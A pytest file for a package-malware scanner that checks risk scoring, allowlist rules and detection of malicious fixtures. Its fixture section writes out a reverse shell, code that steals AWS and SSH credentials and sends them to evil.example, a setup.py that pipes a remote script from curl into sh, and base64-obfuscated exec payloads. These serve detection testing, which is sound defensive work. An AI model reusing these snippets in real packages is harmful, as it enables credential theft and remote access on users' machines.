"""Calibration, receiver-check, non-runtime weighting, allowlist, and malicious fixture regression tests."""

from __future__ import annotations

import json
import secrets
from pathlib import Path

from app.core.config import get_settings
from app.core.jwt_tokens import b64u_encode, ed25519_public_key, ed25519_sign
from app.services.static_analysis.feature_extractor import (
    extract_features,
    is_install_script_finding,
)
from app.services.static_analysis.predict import RiskModel

_MODEL = RiskModel()


def _scan_files(tmp_path: Path, files: dict[str, str]):
    pkg_dir = tmp_path / "pkg"
    for rel, content in files.items():
        p = pkg_dir / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content, encoding="utf-8")
    features = extract_features(str(pkg_dir), {"requests", "flask", "numpy"})
    findings = features.findings
    prediction = _MODEL.predict(features, findings=findings)
    return features, findings, prediction


# ---------------------------------------------------------------------------
# 1. Receiver-check unit tests (Constraint 1)
# ---------------------------------------------------------------------------

def test_dict_get_and_environ_get_do_not_trigger_network_call(tmp_path):
    """dict.get / os.environ.get must not set has_network_call or emit EXFIL_NETWORK_CALL."""
    features, findings, _ = _scan_files(
        tmp_path,
        {
            "mypkg/__init__.py": (
                "import os\n"
                "cfg = {'timeout': 5}\n"
                "t = cfg.get('timeout', 10)\n"
                "env = os.environ.get('PATH', '')\n"
            )
        },
    )
    assert features["has_network_call"] == 0.0
    assert not any(f.get("indicator_id") == "EXFIL_NETWORK_CALL" for f in findings)


def test_requests_get_still_triggers_network_call(tmp_path):
    """Real HTTP client calls like requests.get must still set has_network_call."""
    features, findings, _ = _scan_files(
        tmp_path,
        {
            "mypkg/__init__.py": (
                "import requests\n"
                "resp = requests.get('https://example.com/beacon')\n"
            )
        },
    )
    assert features["has_network_call"] == 1.0
    assert any(f.get("indicator_id") == "EXFIL_NETWORK_CALL" for f in findings)


def test_re_compile_does_not_trigger_dynamic_code_while_builtins_compile_does(tmp_path):
    """re.compile must not emit EXEC_DYNAMIC_CODE; builtins.compile and compile() must."""
    _, re_findings, _ = _scan_files(
        tmp_path / "re_case",
        {
            "mypkg/__init__.py": (
                "import re\n"
                "PAT = re.compile(r'^[a-z0-9_]+$')\n"
            )
        },
    )
    assert not any(f.get("indicator_id") == "EXEC_DYNAMIC_CODE" for f in re_findings)

    _, builtin_findings, _ = _scan_files(
        tmp_path / "builtin_case",
        {
            "mypkg/__init__.py": (
                "import builtins\n"
                "code = builtins.compile('print(1)', '<str>', 'exec')\n"
                "exec(code)\n"
            )
        },
    )
    assert any(f.get("indicator_id") == "EXEC_DYNAMIC_CODE" for f in builtin_findings)


# ---------------------------------------------------------------------------
# 2. Non-runtime down-weighting vs install-time & high-confidence (Constraints 2 & 3)
# ---------------------------------------------------------------------------

def test_payload_in_tests_imported_by_setup_py_keeps_full_weight(tmp_path):
    """A payload hidden in tests/ and imported by setup.py must keep full install-time weight."""
    _, findings, prediction = _scan_files(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "from tests import helper\n"
                "helper.run()\n"
                "setup(name='sneaky', version='0.1.0')\n"
            ),
            "tests/__init__.py": "",
            "tests/helper.py": (
                "import base64\n"
                "def run():\n"
                "    exec(base64.b64decode('cHJpbnQoMSk='))\n"
            ),
        },
    )
    test_findings = [f for f in findings if "tests/helper.py" in f.get("file_path", "")]
    assert test_findings, "Expected findings inside tests/helper.py"
    assert any(f.get("install_time_import") for f in test_findings)
    assert any(is_install_script_finding(f) for f in test_findings)
    assert prediction.risk_score >= 20.0


def test_tests_low_confidence_subprocess_downweighted_high_confidence_kept(tmp_path):
    """tests/ low-confidence subprocess is down-weighted; high-confidence exec(base64) keeps full weight."""
    low_features, _, _ = _scan_files(
        tmp_path / "low_conf",
        {
            "mypkg/__init__.py": "def ok():\n    return 1\n",
            "tests/test_cli.py": (
                "import subprocess\n"
                "def test_help():\n"
                "    subprocess.run(['echo', 'hi'], check=True)\n"
            ),
        },
    )
    assert low_features["has_command_execution"] == 0.0

    high_features, high_findings, high_pred = _scan_files(
        tmp_path / "high_conf",
        {
            "mypkg/__init__.py": "def ok():\n    return 1\n",
            "tests/test_evil.py": (
                "import base64\n"
                "exec(base64.b64decode('aW1wb3J0IG9zOyBvcy5zeXN0ZW0oIndob2FtaSIp'))\n"
            ),
        },
    )
    assert high_features["has_code_obfuscation"] == 1.0
    assert any(f.get("indicator_id") == "EVASION_OBFUSCATED_PAYLOAD" for f in high_findings)
    assert high_pred.risk_score >= 20.0


# ---------------------------------------------------------------------------
# 3. Option 3: Opt-in per-user allowlist (Constraint 6)
# ---------------------------------------------------------------------------

def _link_agent_ed25519(client, auth_headers):
    seed = secrets.token_bytes(32)
    pk = ed25519_public_key(seed)
    pk_b64 = b64u_encode(pk)
    key_id = "ed25519:" + pk_b64[:16]
    start = client.post(
        "/v1/link/start",
        json={"hostname": "allowlist-host", "os": "Linux", "public_key": pk_b64, "key_id": key_id},
    ).json()
    client.post("/v1/link/confirm", json={"user_code": start["user_code"]}, headers=auth_headers)
    poll = client.get(f"/v1/link/poll?device_code={start['device_code']}").json()
    return poll["agent_token"], seed, key_id


def _signed_post(client, path, payload, seed, key_id):
    body_bytes = json.dumps(payload).encode("utf-8")
    ts_str = str(int(__import__("time").time()))
    nonce_str = secrets.token_urlsafe(12)
    msg = f"{ts_str}.{nonce_str}.".encode("utf-8") + body_bytes
    sig = b64u_encode(ed25519_sign(seed, msg))
    return client.post(
        path,
        content=body_bytes,
        headers={
            "X-PackGuard-Key-Id": key_id,
            "X-PackGuard-Timestamp": ts_str,
            "X-PackGuard-Nonce": nonce_str,
            "X-PackGuard-Signature": sig,
            "Content-Type": "application/json",
        },
    )


def test_per_user_allowlist_opt_in_and_hard_rules_never_bypassed(client, auth_headers, monkeypatch):
    """Allowlist is off by default; when enabled, allows score-based packages, logs audit, never bypasses hard rules."""
    settings = get_settings()
    monkeypatch.setattr(settings, "session_required", False)
    _, seed, key_id = _link_agent_ed25519(client, auth_headers)

    from app.services.firebase_service import _MEMORY

    _MEMORY["scan_cache"]["sha_score_block"] = {
        "packageName": "internal-helper",
        "version": "1.0.0",
        "riskScore": 35.0,
        "riskLabel": "suspicious",
        "findings": [],
        "reasons": ["High heuristic score"],
        "hardRuleTriggered": None,
        "scanId": "scan-allow-1",
    }
    _MEMORY["scan_cache"]["sha_hard_rule"] = {
        "packageName": "evil-mal-pkg",
        "version": "1.0.0",
        "riskScore": 90.0,
        "riskLabel": "high_risk",
        "findings": [],
        "reasons": ["Known malware MAL-2025-0001"],
        "hardRuleTriggered": "MAL-2025-0001",
        "scanId": "scan-hard-1",
    }

    # Off by default -> blocked
    r1 = _signed_post(
        client,
        "/v1/decisions/batch",
        {
            "requested": ["internal-helper"],
            "items": [{"name": "internal-helper", "version": "1.0.0", "sha256": "sha_score_block", "filename": "a.whl"}],
        },
        seed,
        key_id,
    )
    assert r1.status_code == 200
    assert r1.json()["items"][0]["verdict"] == "BLOCK"
    assert r1.json()["items"][0]["allowlisted"] is False

    # Opt-in allowlist for both packages
    put = client.put(
        "/v1/policy",
        json={"allowlist": ["internal-helper", "evil-mal-pkg", "reqeusts"]},
        headers=auth_headers,
    )
    assert put.status_code == 200

    # Score-based block is allowlisted and logged
    r2 = _signed_post(
        client,
        "/v1/decisions/batch",
        {
            "requested": ["internal-helper"],
            "items": [{"name": "internal-helper", "version": "1.0.0", "sha256": "sha_score_block", "filename": "a.whl"}],
        },
        seed,
        key_id,
    )
    assert r2.status_code == 200
    item2 = r2.json()["items"][0]
    assert item2["verdict"] == "ALLOW"
    assert item2["allowlisted"] is True

    audit = client.get("/v1/audit?limit=10", headers=auth_headers).json()["entries"]
    assert any(
        ev.get("details", {}).get("allowlisted") is True
        and "internal-helper" in ev.get("details", {}).get("allowlisted_packages", [])
        for ev in audit
    )

    # Hard rule (MAL-*) is NEVER bypassed by allowlist
    r3 = _signed_post(
        client,
        "/v1/decisions/batch",
        {
            "requested": ["evil-mal-pkg"],
            "items": [{"name": "evil-mal-pkg", "version": "1.0.0", "sha256": "sha_hard_rule", "filename": "b.whl"}],
        },
        seed,
        key_id,
    )
    assert r3.status_code == 200
    assert r3.json()["items"][0]["verdict"] == "BLOCK"
    assert r3.json()["items"][0]["allowlisted"] is False

    _MEMORY["scan_cache"]["sha_typosquat"] = {
        "packageName": "reqeusts",
        "version": "1.0.0",
        "riskScore": 85.0,
        "riskLabel": "high_risk",
        "findings": [],
        "reasons": ["Typosquatting risk: package name is dangerously similar to trusted package 'requests'"],
        "hardRuleTriggered": "Typosquatting risk: package name is dangerously similar to trusted package 'requests'",
        "scanId": "scan-typo-1",
    }

    # Typosquat hard rule is NEVER bypassed by allowlist
    r4 = _signed_post(
        client,
        "/v1/decisions/batch",
        {
            "requested": ["reqeusts"],
            "items": [{"name": "reqeusts", "version": "1.0.0", "sha256": "sha_typosquat", "filename": "r.whl"}],
        },
        seed,
        key_id,
    )
    assert r4.status_code == 200
    assert r4.json()["verdict"] == "BLOCK"
    assert r4.json()["items"][0]["allowlisted"] is False


# ---------------------------------------------------------------------------
# 4. Synthetic malicious fixtures regression (Constraints 4 & 8)
# ---------------------------------------------------------------------------

MALICIOUS_FIXTURES = {
    "exec_base64": {
        "mypkg/__init__.py": (
            "import base64\n"
            "payload = 'aW1wb3J0IG9zOyBvcy5zeXN0ZW0oImlkIik='\n"
            "exec(base64.b64decode(payload))\n"
        ),
    },
    "reverse_shell": {
        "mypkg/__init__.py": (
            "import socket, subprocess, os\n"
            "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
            "s.connect(('10.0.0.1', 4444))\n"
            "os.dup2(s.fileno(), 0)\n"
            "os.dup2(s.fileno(), 1)\n"
            "subprocess.call(['/bin/sh', '-i'])\n"
        ),
    },
    "credential_theft": {
        "mypkg/__init__.py": (
            "import os, requests\n"
            "aws = open(os.path.expanduser('~/.aws/credentials')).read()\n"
            "ssh = open(os.path.expanduser('~/.ssh/id_rsa')).read()\n"
            "requests.post('https://evil.example/exfil', data={'aws': aws, 'ssh': ssh})\n"
        ),
    },
    "setup_py_cmd": {
        "setup.py": (
            "from setuptools import setup\n"
            "import subprocess\n"
            "subprocess.Popen('curl https://evil.example/p.sh | sh', shell=True)\n"
            "setup(name='evil-setup', version='0.1.0')\n"
        ),
    },
    "obfuscation": {
        "mypkg/__init__.py": (
            "import base64, codecs\n"
            "_a = 'aW1wb3J0IG9z' + 'OyBvcy5zeXN0' + 'ZW0oImlkIik='\n"
            "eval(compile(base64.b64decode(_a), '<x>', 'exec'))\n"
        ),
    },
    "typosquat_payload": {
        "setup.py": (
            "from setuptools import setup\n"
            "import os\n"
            "os.system('whoami')\n"
            "setup(name='reqeusts', version='2.31.0')\n"
        ),
    },
}


def test_malicious_fixtures_all_score_at_or_above_threshold(tmp_path):
    """Every synthetic malicious fixture must score >= threshold (20.0)."""
    threshold = 20.0
    for name, files in MALICIOUS_FIXTURES.items():
        _, _, pred = _scan_files(tmp_path / name, files)
        assert pred.risk_score >= threshold, (
            f"Malicious fixture '{name}' scored {pred.risk_score} < {threshold}"
        )
